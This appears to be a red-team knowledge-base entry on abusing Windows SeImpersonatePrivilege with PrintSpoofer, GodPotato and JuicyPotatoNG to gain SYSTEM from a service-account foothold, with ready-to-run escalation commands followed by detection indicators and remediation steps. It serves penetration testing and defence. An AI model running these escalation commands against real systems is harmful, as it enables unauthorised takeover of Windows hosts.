---
id: PE-SEIMPERSONATE-POTATO-2
title: "SeImpersonatePrivilege Abuse to SYSTEM (PrintSpoofer / Potato family)"
category: privilege-escalation
attack: ["T1134.001", "T1134.002"]
platforms: ["windows"]
tags: ["seimpersonate", "printspoofer", "potato", "token-impersonation", "service-account", "system"]
tools: ["printspoofer", "godpotato", "juicypotatong"]
risk: high
---
# SeImpersonatePrivilege Abuse to SYSTEM (PrintSpoofer / Potato family)

> **ATT&CK:** T1134.001, T1134.002 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** high

## Overview

Service accounts (IIS AppPool, MSSQL, etc.) commonly hold SeImpersonatePrivilege. Tools in the 'Potato' family and PrintSpoofer coerce a SYSTEM-level service to authenticate to an attacker-controlled named pipe or RPC/DCOM endpoint, then impersonate the resulting SYSTEM token to launch a process as NT AUTHORITY\SYSTEM. This is the standard escalation from a service-account foothold (for example a web shell running as the app-pool identity) on modern Windows.

## Commands

```bash
# Confirm SeImpersonatePrivilege (and/or SeAssignPrimaryTokenPrivilege) is present and enabled - its presence is the prerequisite for the entire Potato family.
whoami /priv
# PrintSpoofer needs the Print Spooler service running; if it is disabled, fall back to GodPotato/JuicyPotatoNG, which do not depend on it.
sc.exe query spooler
# Abuse the print spooler (named-pipe coercion) to impersonate SYSTEM and spawn an interactive SYSTEM cmd. Use -c <cmd> to run a specific command instead.
PrintSpoofer64.exe -i -c cmd
# DCOM/RPC-based SYSTEM impersonation that works across modern Windows 10/11 and Server builds where older Potatoes fail; match the binary to the installed .NET version.
GodPotato-NET4.exe -cmd "cmd /c whoami"
# Updated Juicy Potato variant for newer Windows; -t * tries both token-creation functions, -p is the program to launch as SYSTEM, -a its arguments.
JuicyPotatoNG.exe -t * -p C:\Windows\System32\cmd.exe -a "/c whoami"
```

## Detection & OPSEC

The decisive IOC is a parent-child anomaly - a service account process (w3wp.exe, sqlservr.exe, etc.) spawning cmd.exe/powershell.exe running as NT AUTHORITY\SYSTEM - visible in Sysmon Event ID 1 (ProcessCreate) and EDR. Named-pipe creation/connection is logged by Sysmon Event IDs 17/18, and the tools' default pipe names are signatured by many EDRs; dropping the (often unsigned) exploit binary raises Sysmon Event ID 11. Security Events 4624/4672 show a new SYSTEM logon with special privileges. Loud on monitored hosts: Potato tooling is widely detected, so these are high-signal escalations.

## Remediation

Remove SeImpersonatePrivilege from service accounts that don't require it, and run services under low-privilege virtual accounts or group Managed Service Accounts (gMSA) with least privilege rather than over-privileged custom accounts. Keep Windows patched and disable the Print Spooler on servers that don't print (also mitigates PrintNightmare). Deploy application control (WDAC/AppLocker) to block unsigned exploit binaries, and alert in EDR/SIEM on service accounts spawning command interpreters as SYSTEM and on known Potato named-pipe patterns.

## References

- https://attack.mitre.org/techniques/T1134/001/
- https://github.com/itm4n/PrintSpoofer
- https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.html

